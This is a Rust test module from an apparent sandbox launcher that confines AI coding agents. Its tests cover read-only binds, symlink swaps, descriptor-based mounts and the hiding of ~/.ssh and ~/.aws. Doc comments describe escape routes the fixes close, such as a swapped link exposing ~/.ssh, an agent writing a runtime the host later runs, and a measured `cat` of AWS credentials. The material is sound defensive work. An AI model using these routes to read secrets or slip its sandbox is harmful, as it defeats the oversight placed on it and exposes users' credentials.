        let pins = linux_pins(&hidden);
        assert!(
            pins.contains(&(PinRoot::Project, PathBuf::from("/home/dev/proj/third"))),
            "{pins:?}"
        );
        assert!(
            !pins
                .iter()
                .any(|(_, folder)| folder.starts_with("/home/dev/proj/vendor")),
            "{pins:?}"
        );
        // One that holds the project is laid before it, so the project
        // stays writable in it.
        let mut around = inputs(&["claude"]);
        around.args.project = PathBuf::from("/home/dev/.cache/root/app");
        around.deny_paths.clear();
        around.args.extra_ro = vec![PathBuf::from("/home/dev/.cache/root")];
        let a = build_linux_jail(&around).unwrap().bwrap_args;
        let ro_at = a
            .windows(3)
            .position(|w| w[0] == "--ro-bind-try" && w[1] == "/home/dev/.cache/root")
            .unwrap();
        let project_at = a
            .windows(3)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/.cache/root/app")
            .unwrap();
        assert!(ro_at < project_at, "{a:?}");
        // macOS: each denied after the allow of the folder that holds it.
        let profile = build_macos_profile(&input).unwrap().profile;
        let find = |rule: &str| {
            profile
                .find(rule)
                .unwrap_or_else(|| panic!("{rule} in {profile}"))
        };
        let deny = |path: &str| find(&format!("(deny file-write* (subpath \"{path}\"))"));
        let allow = |path: &str| find(&format!("(allow file-write* (subpath \"{path}\"))"));
        assert!(allow("/home/dev/proj") < deny("/home/dev/proj/vendor"));
        assert!(allow("/home/dev/main/.git") < deny("/home/dev/main/.git/hooks"));
        deny("/opt/sdk");
        deny("/home/dev/proj/third/lib");
        assert!(macos_pins(&input).contains(&PathBuf::from("/home/dev/proj/third")));
        let profile = build_macos_profile(&around).unwrap().profile;
        let denied = profile
            .find("(deny file-write* (subpath \"/home/dev/.cache/root\"))")
            .expect("the read-only path is denied");
        let again = profile
            .rfind("(allow file-write* (subpath \"/home/dev/.cache/root/app\"))")
            .expect("the project's write again");
        assert!(denied < again, "{profile}");
    }

    /// A read-only bind shows a reader what is there: the home, an ancestor
    /// of it, a protected directory or a place in one, and (with
    /// `--identity`) the host's `/run` and `/sys` are refused. A home folder
    /// the jail shows already that holds a protected directory
    /// (`~/.config`) is not (CWNF-2): it shows nothing new, and the
    /// protected directory is covered again after it.
    ///
    /// FAILS ON REVERT: drop the `extra_ro` loop from `validate_jail_inputs`
    /// and the home is bound read-only.
    #[test]
    fn an_extra_read_only_path_is_held_to_the_writable_rules() {
        for bad in [
            "/home/dev",
            "/home",
            "/",
            "/home/dev/.ssh",
            "/home/dev/.config/innerwarden/llm-key",
            "relative/path",
        ] {
            let mut input = inputs(&["claude"]);
            input.args.extra_ro = vec![PathBuf::from(bad)];
            assert!(validate_jail_inputs(&input).is_err(), "{bad}");
        }
        let mut config = inputs(&["claude"]);
        config.args.extra_ro = vec![PathBuf::from("/home/dev/.config")];
        assert!(validate_jail_inputs(&config).is_ok());
        let a = build_linux_jail(&config).unwrap().bwrap_args;
        let ro = a
            .windows(3)
            .position(|w| w == ["--ro-bind-try", "/home/dev/.config", "/home/dev/.config"])
            .unwrap();
        let covered = a
            .windows(2)
            .rposition(|w| w == ["--tmpfs", "/home/dev/.config/innerwarden"])
            .unwrap();
        assert!(ro < covered, "{a:?}");
        for sealed in ["/run/user/1000", "/sys/fs/cgroup"] {
            let mut input = inputs(&["claude"]);
            input.args.identity = true;
            input.args.extra_ro = vec![PathBuf::from(sealed)];
            assert!(validate_jail_inputs(&input).is_err(), "{sealed}");
        }
        let mut fine = inputs(&["claude"]);
        fine.args.identity = true;
        fine.args.extra_ro = vec![PathBuf::from("/opt/sdk"), PathBuf::from("/home/dev/tools")];
        assert!(validate_jail_inputs(&fine).is_ok());
    }

    // -- a profile's read-only path, where its links lead ------------------------

    /// What [`screen_extra_paths`] knows of a Linux jail whose home folders
    /// `~/.local` and `~/.config` and project `~/proj` are there as named:
    /// each shown at its own place and written, with the system's folders.
    fn plain_extra_jail() -> (Vec<(PathBuf, PathBuf)>, Vec<PathBuf>) {
        let mut shown: Vec<(PathBuf, PathBuf)> =
            ["/home/dev/.local", "/home/dev/.config", "/home/dev/proj"]
                .iter()
                .map(|path| (PathBuf::from(path), PathBuf::from(path)))
                .collect();
        let writable: Vec<PathBuf> = shown.iter().map(|(jail, _)| jail.clone()).collect();
        shown.extend(
            LINUX_SYSTEM_SHOWN
                .iter()
                .map(|path| (PathBuf::from(path), PathBuf::from(path))),
        );
        (shown, writable)
    }

    /// What the launcher finds on the host of
    /// [`a_link_a_jail_can_change_never_shows_what_the_jail_shows_nothing_else_of`]:
    /// `~/.local/share/demo` a link to `~/.ssh` that an earlier jail put
    /// there; `~/shared` the person's own link (in the home, which no jail
    /// writes) to `~/private`; `~/.local/share/claude/versions` a link to
    /// `versions-real` beside it; `/opt/sdk` a folder; `~/loop` a loop.
    fn extra_host(path: &Path) -> ExtraFound {
        let found = |to: &str, links: &[&str]| ExtraFound::Found {
            leads_to: PathBuf::from(to),
            links: links.iter().map(PathBuf::from).collect(),
        };
        match path.to_str().unwrap() {
            "/home/dev/.local/share/demo" => {
                found("/home/dev/.ssh", &["/home/dev/.local/share/demo"])
            }
            "/home/dev/shared/ro" => found("/home/dev/private/ro", &["/home/dev/shared"]),
            "/home/dev/.local/share/claude/versions" => found(
                "/home/dev/.local/share/claude/versions-real",
                &["/home/dev/.local/share/claude/versions"],
            ),
            "/opt/sdk" => found("/opt/sdk", &[]),
            "/home/dev/loop" => ExtraFound::Loop,
            path if !plain_absolute(Path::new(path)) => ExtraFound::NotPlain,
            _ => ExtraFound::Missing,
        }
    }

    /// CWNF (CW-extra-nofollow review): a profile's read-only path is
    /// followed where it leads, and the jail keeps what it can. A link a
    /// program in an earlier jail can change (`~/.local/share/demo`, a link
    /// to `~/.ssh`) to a place the jail shows nothing else of is left out
    /// and said: the bind would show what the link chose. The person's own
    /// link (`~/shared`, in the home, which no jail writes) is followed, as
    /// before this phase: no jail could have put it there, and the path is
    /// shown where it leads. A link a jail can change to a place the jail
    /// shows already (`versions` a link to `versions-real` beside it, in the
    /// `~/.local` every jail writes) keeps that place read-only, and says the
    /// link itself cannot be held. One not plain, or whose links loop, is
    /// left out and said; one not there is left out without a word.
    ///
    /// FAILS ON REVERT: follow every link (no `steering_link` check) and the
    /// jail lays `~/.ssh`; drop every path a link is on (as this phase did)
    /// and `~/private/ro` and `versions-real` are left out, the latter
    /// writable.
    #[test]
    fn a_link_a_jail_can_change_never_shows_what_the_jail_shows_nothing_else_of() {
        let (shown, writable) = plain_extra_jail();
        let mut profile = args(&["claude"]);
        profile.extra_ro = paths(&[
            "/home/dev/.local/share/demo",
            "/home/dev/shared/ro",
            "/home/dev/.local/share/claude/versions",
            "/opt/sdk",
            "/home/dev/gone",
            "relative/ro",
            "/home/dev/loop",
        ]);
        let said = screen_extra_paths(
            &mut profile,
            extra_host,
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: true,
            },
        );
        assert_eq!(
            profile.extra_ro,
            paths(&[
                "/home/dev/private/ro",
                "/home/dev/.local/share/claude/versions-real",
                "/opt/sdk",
            ])
        );
        assert!(profile.extra_ro_sources.is_empty());
        assert!(profile.extra_ro_links.is_empty());
        assert_eq!(
            said,
            [
                "/home/dev/.local/share/demo is a link in a folder a program in the jail can \
                 write, and the jail shows nothing else of where it leads: the jail does not \
                 follow it, and starts without the extra path; list the real folder instead",
                "/home/dev/.local/share/claude/versions is a link in a folder a program in the \
                 jail can write: the jail keeps /home/dev/.local/share/claude/versions-real, \
                 where it leads, read-only, but that program could replace the link; to keep \
                 /home/dev/.local/share/claude/versions read-only, replace the link with the \
                 folder it leads to",
                "relative/ro is not a plain absolute path; the jail shows an extra path only \
                 as written from the root: list the real folder instead",
                "/home/dev/loop goes through links that loop: the jail starts without it; fix \
                 the link",
            ]
        );
        // A link on the way, not at the path: named with the path.
        let mut on_the_way = args(&["claude"]);
        on_the_way.extra_ro = paths(&["/home/dev/.cache/a/ro"]);
        let said = screen_extra_paths(
            &mut on_the_way,
            |_| ExtraFound::Found {
                leads_to: PathBuf::from("/home/dev/Documents/ro"),
                links: paths(&["/home/dev/.cache/a"]),
            },
            ExtraJail {
                shown: &shown,
                writable: &paths(&["/home/dev/.cache"]),
                macos: false,
                binds_fds: true,
            },
        );
        assert!(on_the_way.extra_ro.is_empty());
        assert_eq!(said.len(), 1);
        assert!(
            said[0].starts_with(
                "/home/dev/.cache/a (on the way to the extra path /home/dev/.cache/a/ro) is a \
                 link in a folder a program in the jail can write"
            ),
            "{said:?}"
        );
        // The Linux jail lays the kept paths, and nothing at the link or
        // where it led.
        let mut input = identified_inputs();
        input.args.extra_ro = profile.extra_ro.clone();
        assert!(validate_jail_inputs(&input).is_ok());
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        for kept in [
            "/home/dev/private/ro",
            "/home/dev/.local/share/claude/versions-real",
            "/opt/sdk",
        ] {
            assert!(
                a.windows(3).any(|w| w == ["--ro-bind-try", kept, kept]),
                "{kept}: {a:?}"
            );
        }
        assert!(
            !a.iter().any(|arg| arg == "/home/dev/.local/share/demo"),
            "{a:?}"
        );
        // A writable path is never followed: one with a link on its way is
        // left out and said.
        let mut writable_path = args(&["claude"]);
        writable_path.extra_rw = paths(&["/home/dev/shared/ro", "/opt/sdk"]);
        let said = screen_extra_paths(
            &mut writable_path,
            extra_host,
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: true,
            },
        );
        assert_eq!(writable_path.extra_rw, paths(&["/opt/sdk"]));
        assert_eq!(
            said,
            [
                "/home/dev/shared (on the way to the extra path /home/dev/shared/ro) is a link; \
              the jail follows no link in a writable extra path: list the real folder instead"
            ]
        );
        // No extra path: nothing is asked and nothing is said.
        let mut plain = args(&["claude"]);
        let said = screen_extra_paths(&mut plain, |path| panic!("asked about {path:?}"), {
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: true,
            }
        });
        assert!(said.is_empty());
        assert_eq!(plain, args(&["claude"]));
    }

    /// CWNF-BRK-1, CWNF-BRK-3: a read-only path through the person's own
    /// link is laid where the jail shows the place it leads to. `~/.local`
    /// a link to `/data/dev/.local`: the jail binds that folder at
    /// `~/.local`, so the runtime's versions are laid read-only at
    /// `~/.local/share/claude/versions`, from the host folder they lead to
    /// (the bind at `/data/dev/...` this phase's remedy led to sat beside
    /// the one the agent runs through, which stayed writable). `~/code` a
    /// link to `/data/code`, with the project `~/code/app` taken where it
    /// leads: the vendor folder is laid read-only in the project, after its
    /// bind (this phase dropped it, and the project's bind left it
    /// writable). On macOS each is denied writing as named and where it
    /// leads, the latter after the project's write.
    ///
    /// FAILS ON REVERT: lay each path where it leads only (no
    /// [`jail_views`]) and the versions are bound at `/data/dev/...`, which
    /// the jail does not show at that name; drop them (this phase) and
    /// neither is read-only.
    #[test]
    fn a_read_only_path_through_the_persons_own_link_is_laid_where_the_jail_shows_it() {
        let versions = "/home/dev/.local/share/claude/versions";
        let versions_host = "/data/dev/.local/share/claude/versions";
        let host = |path: &Path| match path.to_str().unwrap() {
            "/home/dev/.local/share/claude/versions" => ExtraFound::Found {
                leads_to: PathBuf::from(versions_host),
                links: paths(&["/home/dev/.local"]),
            },
            "/home/dev/code/app/vendor" => ExtraFound::Found {
                leads_to: PathBuf::from("/data/code/app/vendor"),
                links: paths(&["/home/dev/code"]),
            },
            _ => ExtraFound::Missing,
        };
        let shown = vec![
            (
                PathBuf::from("/home/dev/.local"),
                PathBuf::from("/data/dev/.local"),
            ),
            (
                PathBuf::from("/data/code/app"),
                PathBuf::from("/data/code/app"),
            ),
        ];
        let writable = paths(&["/home/dev/.local", "/data/dev/.local", "/data/code/app"]);
        let mut profile = args(&["claude"]);
        profile.project = PathBuf::from("/data/code/app");
        profile.extra_ro = paths(&[versions, "/home/dev/code/app/vendor"]);
        let linux = {
            let mut linux = profile.clone();
            let said = screen_extra_paths(
                &mut linux,
                host,
                ExtraJail {
                    shown: &shown,
                    writable: &writable,
                    macos: false,
                    binds_fds: true,
                },
            );
            assert!(said.is_empty(), "{said:?}");
            linux
        };
        assert_eq!(linux.extra_ro, paths(&[versions, "/data/code/app/vendor"]));
        assert_eq!(
            linux.extra_ro_sources,
            [(PathBuf::from(versions), PathBuf::from(versions_host))]
        );
        let mut input = identified_inputs();
        input.deny_paths.clear();
        input.args = ContainArgs {
            identity: true,
            ..linux
        };
        assert!(validate_jail_inputs(&input).is_ok());
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            a.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {a:?}"))
        };
        let local = at(&["--bind", "/home/dev/.local", "/home/dev/.local"]);
        let ro = at(&["--ro-bind-try", versions_host, versions]);
        let project = at(&["--bind", "/data/code/app", "/data/code/app"]);
        let vendor = at(&[
            "--ro-bind-try",
            "/data/code/app/vendor",
            "/data/code/app/vendor",
        ]);
        assert!(local < ro && project < vendor, "{a:?}");
        // The read-only path is where the jail shows the runtime, and the
        // folder above it is pinned there.
        assert!(
            linux_pins(&input).contains(&(
                PinRoot::Home,
                PathBuf::from("/home/dev/.local/share/claude")
            )),
            "{:?}",
            linux_pins(&input)
        );
        // macOS: denied as named and where it leads, each link kept.
        let mut mac = profile.clone();
        let said = screen_extra_paths(
            &mut mac,
            host,
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: true,
                binds_fds: false,
            },
        );
        assert!(said.is_empty(), "{said:?}");
        assert_eq!(
            mac.extra_ro,
            paths(&[
                versions,
                versions_host,
                "/home/dev/code/app/vendor",
                "/data/code/app/vendor",
            ])
        );
        assert_eq!(
            mac.extra_ro_links,
            paths(&["/home/dev/.local", "/home/dev/code"])
        );
        let mut input = inputs(&["claude"]);
        input.deny_paths.clear();
        input.args = mac;
        let profile = build_macos_profile(&input).unwrap().profile;
        let find = |rule: &str| {
            profile
                .find(rule)
                .unwrap_or_else(|| panic!("{rule} in {profile}"))
        };
        for path in [versions, versions_host, "/home/dev/code/app/vendor"] {
            find(&format!("(deny file-write* (subpath \"{path}\"))"));
        }
        assert!(
            find("(allow file-write* (subpath \"/data/code/app\"))")
                < find("(deny file-write* (subpath \"/data/code/app/vendor\"))")
        );
        // A link in a folder the jail may write is kept in place; the
        // person's own in the home, which it may not, needs no rule.
        let pins = macos_pins(&input);
        assert!(
            pins.contains(&PathBuf::from("/home/dev/.local")),
            "{pins:?}"
        );
        assert!(!pins.contains(&PathBuf::from("/home/dev/code")), "{pins:?}");
    }

    /// CWNF-2 on macOS: the sandbox lets the jail read everywhere, so a
    /// read-only path only denies writing, and a deny shows nothing: a
    /// path that is a link is denied as named and where it leads, never
    /// left out, and the link is kept in place. This phase left it out, and
    /// the agent wrote the runtime the host runs later. One that leads into
    /// a place the jail hides is left out there (it is hidden, written by
    /// nothing), and kept as named.
    ///
    /// FAILS ON REVERT: leave a path a link is on out on macOS (this
    /// phase) and `versions-real` is not denied.
    #[test]
    fn on_macos_a_read_only_path_is_denied_as_named_and_where_it_leads() {
        let (shown, writable) = plain_extra_jail();
        let mut profile = args(&["claude"]);
        profile.extra_ro = paths(&[
            "/home/dev/.local/share/claude/versions",
            "/home/dev/.local/share/demo",
        ]);
        let said = screen_extra_paths(
            &mut profile,
            extra_host,
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: true,
                binds_fds: false,
            },
        );
        assert!(said.is_empty(), "{said:?}");
        assert_eq!(
            profile.extra_ro,
            paths(&[
                "/home/dev/.local/share/claude/versions",
                "/home/dev/.local/share/claude/versions-real",
                "/home/dev/.local/share/demo",
                "/home/dev/.ssh",
            ])
        );
        let mut input = inputs(&["claude"]);
        input.args.extra_ro = profile.extra_ro.clone();
        input.args.extra_ro_links = profile.extra_ro_links.clone();
        let left = extra_paths_left_out(&input, true);
        assert_eq!(
            left.iter()
                .map(|(path, _)| path.clone())
                .collect::<Vec<_>>(),
            paths(&["/home/dev/.ssh"])
        );
        leave_out_extra_paths(&mut input.args, &left);
        let profile = build_macos_profile(&input).unwrap().profile;
        for denied in [
            "/home/dev/.local/share/claude/versions",
            "/home/dev/.local/share/claude/versions-real",
            "/home/dev/.local/share/demo",
        ] {
            assert!(
                profile.contains(&format!("(deny file-write* (subpath \"{denied}\"))")),
                "{denied}: {profile}"
            );
        }
        let pins = macos_pins(&input);
        for kept in [
            "/home/dev/.local/share/claude/versions",
            "/home/dev/.local/share/demo",
        ] {
            assert!(pins.contains(&PathBuf::from(kept)), "{kept}: {pins:?}");
            assert!(
                profile.contains(&macos_pin_rule(Path::new(kept))),
                "{kept}: {profile}"
            );
        }
    }

    /// CWNF-1 (old bubblewrap): a read-only path in a folder a jail writes,
    /// or through a link there, can be held in place only from a
    /// descriptor: by name, a program in an earlier jail could swap it for a
    /// link between the launcher's look and bwrap's mount, and the bind
    /// would show where that link leads (measured: the host's `/tmp` in an
    /// identified jail). Where bwrap binds no descriptor it is left out and
    /// said; one no jail can change (`/opt/sdk`, `~/private/ro` through the
    /// person's own link) is still bound by name.
    ///
    /// FAILS ON REVERT: keep every path where bwrap binds no descriptor and
    /// `versions-real` is bound by name.
    #[test]
    fn a_path_a_jail_can_change_is_left_out_where_bwrap_binds_no_descriptor() {
        let (shown, writable) = plain_extra_jail();
        let mut profile = args(&["claude"]);
        profile.extra_ro = paths(&[
            "/home/dev/shared/ro",
            "/home/dev/.local/share/claude/versions",
            "/opt/sdk",
        ]);
        let said = screen_extra_paths(
            &mut profile,
            extra_host,
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: false,
            },
        );
        assert_eq!(
            profile.extra_ro,
            paths(&["/home/dev/private/ro", "/opt/sdk"])
        );
        assert_eq!(
            said,
            [extra_not_held(Path::new(
                "/home/dev/.local/share/claude/versions"
            ))]
        );
        assert!(said[0].contains("--ro-bind-fd") && said[0].contains("does not make it read-only"));
        // A real folder in a folder a jail writes, the same way.
        let mut real = args(&["claude"]);
        real.extra_ro = paths(&["/home/dev/.local/share/tool"]);
        let said = screen_extra_paths(
            &mut real,
            |path| ExtraFound::Found {
                leads_to: path.to_path_buf(),
                links: Vec::new(),
            },
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: false,
            },
        );
        assert!(real.extra_ro.is_empty() && said.len() == 1, "{said:?}");
        // The home folder itself, whose entry is in the home: kept.
        let mut whole = args(&["claude"]);
        whole.extra_ro = paths(&["/home/dev/.local"]);
        screen_extra_paths(
            &mut whole,
            |path| ExtraFound::Found {
                leads_to: path.to_path_buf(),
                links: Vec::new(),
            },
            ExtraJail {
                shown: &shown,
                writable: &writable,
                macos: false,
                binds_fds: false,
            },
        );
        assert_eq!(whole.extra_ro, paths(&["/home/dev/.local"]));
    }

    /// CRIT-2: where bwrap binds no folder from a descriptor, a read-only
    /// path in a folder a jail writes is left out (the jail shows it, and its
    /// programs write it), where the jail before this change kept it
    /// read-only by name. The jail still starts and says so, unless its
    /// profile starts it only once the host admitted it: such a profile
    /// asked for every defence in effect, and the launch stops, naming each
    /// such path and the remedy. A bwrap that binds from descriptors, or a
    /// path no jail can change, leaves nothing to refuse.
    ///
    /// FAILS ON REVERT: record no left-out path (`unheld`), or refuse
    /// nothing under `only_when_admitted`, and the jail starts with
    /// `versions` writable.
    #[test]
    fn a_strict_profile_never_starts_with_a_read_only_path_this_bwrap_cannot_keep() {
        use innerwarden_agent_guard::profiles::JailStart;
        let (shown, writable) = plain_extra_jail();
        let screen = |binds_fds: bool, listed: &[&str]| {
            let mut profile = args(&["claude"]);
            profile.extra_ro = paths(listed);
            let said = screen_extra_paths(
                &mut profile,
                |path| ExtraFound::Found {
                    leads_to: path.to_path_buf(),
                    links: Vec::new(),
                },
                ExtraJail {
                    shown: &shown,
                    writable: &writable,
                    macos: false,
                    binds_fds,
                },
            );
            (profile, said)
        };
        let versions = "/home/dev/.local/share/claude/versions";
        let tool = "/home/dev/.local/share/tool";
        let (old, said) = screen(false, &[versions, "/opt/sdk", tool]);
        assert_eq!(old.extra_ro_unheld, paths(&[versions, tool]));
        assert_eq!(old.extra_ro, paths(&["/opt/sdk"]));
        assert_eq!(
            said,
            [
                extra_not_held(Path::new(versions)),
                extra_not_held(Path::new(tool))
            ]
        );
        assert!(said[0].ends_with(
            "the jail starts without it and does not make it read-only; bubblewrap 0.10.0 or \
             later, or a bubblewrap whose security update added --ro-bind-fd (the current \
             packages of Debian 12, Ubuntu 22.04 and 24.04, and RHEL 9 have it) keeps it"
        ));
        assert_eq!(
            unheld_refused(JailStart::Always, &old.extra_ro_unheld),
            None
        );
        assert_eq!(
            unheld_refused(JailStart::OnlyWhenAdmitted, &old.extra_ro_unheld).as_deref(),
            Some(
                "this bubblewrap binds no folder from a descriptor (--ro-bind-fd), so the jail \
                 cannot keep the profile's read-only paths \
                 /home/dev/.local/share/claude/versions, /home/dev/.local/share/tool read-only \
                 (in a folder a program in the jail can write, or through a link there), and \
                 the profile starts the jail only when admitted (start = \
                 \"only_when_admitted\"): the jail does not start. Install bubblewrap 0.10.0 \
                 or later, or a bubblewrap whose security update added --ro-bind-fd (the \
                 current packages of Debian 12, Ubuntu 22.04 and 24.04, and RHEL 9 have it), \
                 or take them out of extra_ro"
            )
        );
        let one = unheld_refused(JailStart::OnlyWhenAdmitted, &paths(&[versions])).unwrap();
        assert!(
            one.contains(&format!("read-only path {versions} read-only"))
                && one.ends_with("or take it out of extra_ro"),
            "{one}"
        );
        // A bwrap that binds from descriptors keeps them: nothing to refuse.
        let (new, said) = screen(true, &[versions, "/opt/sdk", tool]);
        assert!(
            new.extra_ro_unheld.is_empty() && said.is_empty(),
            "{said:?}"
        );
        assert_eq!(new.extra_ro, paths(&[versions, "/opt/sdk", tool]));
        assert_eq!(
            unheld_refused(JailStart::OnlyWhenAdmitted, &new.extra_ro_unheld),
            None
        );
        // Only paths no jail can change: bound by name, nothing refused.
        let (fixed, _) = screen(false, &["/opt/sdk"]);
        assert!(fixed.extra_ro_unheld.is_empty());
        assert_eq!(fixed.extra_ro, paths(&["/opt/sdk"]));
    }

    /// CWNF-2 (UX first, and the restriction kept): a read-only path never
    /// shows what the jail hides, and is laid wherever that is so. Left out
    /// and said, the jail still starting: one in or at a place the jail
    /// hides (`~/.ssh`, InnerWarden's folder, where `~/.aws` leads), the
    /// home or a folder above it, one under a profile's hidden home path,
    /// with `--identity` one over `/run`; on Linux one that holds a place
    /// the jail hides where the jail shows nothing else of it (`/data`,
    /// which holds where `~/.aws` leads). Laid: one that holds such a place
    /// where the jail shows it already (`~/.config`, which holds
    /// InnerWarden's folder and where `~/.ssh` leads), every place the jail
    /// hides covered again after it; this phase left it out, and the agent
    /// wrote `~/.config/git/config`. On macOS every path that only holds
    /// such a place is laid (a deny shows nothing), and `~/.mozilla`, which
    /// a macOS jail shows, is no place it hides.
    ///
    /// FAILS ON REVERT: refuse a path that holds a place the jail hides
    /// wherever the jail shows it (`paths_overlap`, as this phase did) and
    /// `~/.config` is left out, so writable.
    #[test]
    fn a_read_only_path_never_shows_what_the_jail_hides_and_is_kept_where_it_can_be() {
        let mut input = identified_inputs();
        input.hidden_targets = vec![
            (PathBuf::from("/home/dev/.aws"), PathBuf::from("/data/aws")),
            (
                PathBuf::from("/home/dev/.ssh"),
                PathBuf::from("/home/dev/.config/ssh"),
            ),
        ];
        input.linked_masks = vec![mask("/home/dev/.config/ssh", true)];
        input.hide_paths = vec![mask("/home/dev/.cache/tokens", true)];
        input.args.extra_ro = paths(&[
            "/home/dev/.ssh/keys",
            "/home/dev/.config/innerwarden",
            "/home/dev",
            "/data/aws/creds",
            "/data/aws",
            "/data",
            "/home/dev/.cache/tokens/gh",
            "/run/user/1000",
            "/home/dev/Library/Mail",
            "/home/dev/.mozilla/x",
            "/home/dev/.config",
            "/home/dev/.config/app",
            "/opt/sdk",
        ]);
        assert!(validate_jail_inputs(&input).is_err());
        let left = extra_paths_left_out(&input, false);
        let out: Vec<&str> = left
            .iter()
            .map(|(path, _)| path.to_str().unwrap())
            .collect();
        assert_eq!(
            out,
            [
                "/home/dev/.ssh/keys",
                "/home/dev/.config/innerwarden",
                "/home/dev",
                "/data/aws/creds",
                "/data/aws",
                "/data",
                "/home/dev/.cache/tokens/gh",
                "/run/user/1000",
                "/home/dev/Library/Mail",
                "/home/dev/.mozilla/x",
            ]
        );
        for (path, line) in &left {
            assert!(
                line.contains(path.to_str().unwrap())
                    && line.ends_with("; the jail starts without it")
                    && !line.contains('\n'),
                "{line}"
            );
        }
        assert!(left[3]
            .1
            .contains("where /home/dev/.aws leads, which the jail hides"));
        assert!(left[5].1.contains("it holds '/data/aws'"));
        assert!(left[6]
            .1
            .contains("the hidden home path '/home/dev/.cache/tokens' holds"));
        assert!(left[7].1.contains("which the jail keeps closed"));
        let mut linux = input.clone();
        leave_out_extra_paths(&mut linux.args, &left);
        assert_eq!(
            linux.args.extra_ro,
            paths(&["/home/dev/.config", "/home/dev/.config/app", "/opt/sdk"])
        );
        assert!(validate_jail_inputs(&linux).is_ok());
        let a = build_linux_jail(&linux).unwrap().bwrap_args;
        let config = a
            .windows(3)
            .position(|w| w == ["--ro-bind-try", "/home/dev/.config", "/home/dev/.config"])
            .unwrap_or_else(|| panic!("{a:?}"));
        for hidden in ["/home/dev/.config/innerwarden", "/home/dev/.config/ssh"] {
            let covered = a
                .windows(2)
                .rposition(|w| w == ["--tmpfs", hidden])
                .unwrap_or_else(|| panic!("{hidden}: {a:?}"));
            assert!(config < covered, "{hidden}: {a:?}");
        }
        // macOS: the same, but `/data` is laid (a deny), and `~/.mozilla`
        // is no place a macOS jail hides.
        let left = extra_paths_left_out(&input, true);
        let out: Vec<&str> = left
            .iter()
            .map(|(path, _)| path.to_str().unwrap())
            .collect();
        assert_eq!(
            out,
            [
                "/home/dev/.ssh/keys",
                "/home/dev/.config/innerwarden",
                "/home/dev",
                "/data/aws/creds",
                "/data/aws",
                "/home/dev/.cache/tokens/gh",
                "/run/user/1000",
                "/home/dev/Library/Mail",
            ]
        );
        let mut mac = input.clone();
        mac.args.identity = false;
        leave_out_extra_paths(&mut mac.args, &left);
        let profile = build_macos_profile(&mac).unwrap().profile;
        for denied in ["/data", "/home/dev/.config", "/home/dev/.mozilla/x"] {
            assert!(
                profile.contains(&format!("(deny file-write* (subpath \"{denied}\"))")),
                "{denied}: {profile}"
            );
        }
        // Without `--identity`, `/run` is not the jail's to keep closed.
        let mut plain = inputs(&["claude"]);
        plain.args.extra_ro = paths(&["/run/user/1000"]);
        assert!(extra_paths_left_out(&plain, true).is_empty());
    }

    /// CWNF-1 (tests lens): a read-only path at or inside the place a
    /// hidden dotdir leads to (`~/.aws` a link to `/data/aws`, the path
    /// `/data/aws/creds`) made the planner leave that place as it was
    /// ("where the jail keeps what it needs"), so nothing hid it and the
    /// whole of it was readable (measured on macOS: `cat /data/aws/
    /// credentials` read the secret), while the read-only path was not left
    /// out. Hiding comes first now: the place is hidden where it leads, and
    /// the read-only path in it is left out, on both OSes.
    ///
    /// FAILS ON REVERT: plan the dotdirs with the read-only paths in what
    /// the jail needs (`hiding_first` keeps `read_only_work`) and the place
    /// is left as it was.
    #[test]
    fn a_read_only_path_never_keeps_a_hidden_dotdir_from_being_hidden_where_it_leads() {
        let mut input = identified_inputs();
        input.args.extra_ro = paths(&["/data/aws/creds"]);
        let real = |path: &Path| match path.strip_prefix("/home/dev/.aws") {
            Ok(rest) => Path::new("/data/aws").join(rest),
            Err(_) => path.to_path_buf(),
        };
        let place = HiddenPlace {
            nominal: PathBuf::from("/home/dev/.aws"),
            leads_to: Some(PathBuf::from("/data/aws")),
            there: true,
            is_dir: true,
            steered_by: None,
            inner: false,
        };
        for macos in [false, true] {
            let facts = facts_of(&input, macos, real);
            // What the planner did before: the place was needed.
            let before =
                plan_linked_places(std::slice::from_ref(&place), &facts, &[], false).unwrap();
            assert!(before.hidden.is_empty() && before.left.len() == 1);
            let plan = plan_linked_places(
                std::slice::from_ref(&place),
                &facts.hiding_first(),
                &[],
                false,
            )
            .unwrap();
            assert_eq!(
                plan.hidden,
                [(PathBuf::from("/home/dev/.aws"), PathBuf::from("/data/aws"))]
            );
            assert!(plan.left.is_empty(), "{:?}", plan.left);
            if macos {
                assert_eq!(plan.denies, paths(&["/data/aws"]));
            }
            let mut planned = input.clone();
            planned.hidden_targets = plan.hidden;
            let left = extra_paths_left_out(&planned, macos);
            assert_eq!(left.len(), 1, "{left:?}");
            assert!(left[0]
                .1
                .contains("where /home/dev/.aws leads, which the jail hides"));
        }
    }

    /// CWNF-1: in the real run each pinned folder and each read-only path
    /// is bound from the descriptor the launcher opened just before bwrap
    /// starts (`--bind-fd`, `--ro-bind-fd`), never by a name a program in an
    /// earlier jail could have pointed elsewhere meanwhile; nothing of it is
    /// bound by name. A dry run, and a host whose bwrap binds no
    /// descriptor, bind by name as before.
    ///
    /// FAILS ON REVERT: bind by name whatever `bind_fds` holds and the
    /// read-only path is `--ro-bind-try` from its host folder.
    #[test]
    fn a_place_opened_by_the_launcher_is_bound_from_its_descriptor_alone() {
        let versions = "/home/dev/.local/share/claude/versions";
        let mut input = identified_inputs();
        input.args.extra_ro = paths(&[versions]);
        input.args.extra_ro_sources = vec![(
            PathBuf::from(versions),
            PathBuf::from("/data/dev/.local/share/claude/versions"),
        )];
        let places = places_bound_from_descriptors(&input);
        assert!(
            places.contains(&(
                PathBuf::from(versions),
                PathBuf::from("/data/dev/.local/share/claude/versions"),
                true
            )),
            "{places:?}"
        );
        let pin = PathBuf::from("/home/dev/.local/share/claude");
        assert!(
            places.contains(&(pin.clone(), pin.clone(), false)),
            "{places:?}"
        );
        let by_name = build_linux_jail(&input).unwrap().bwrap_args;
        assert!(by_name.windows(3).any(|w| w
            == [
                "--ro-bind-try",
                "/data/dev/.local/share/claude/versions",
                versions
            ]));
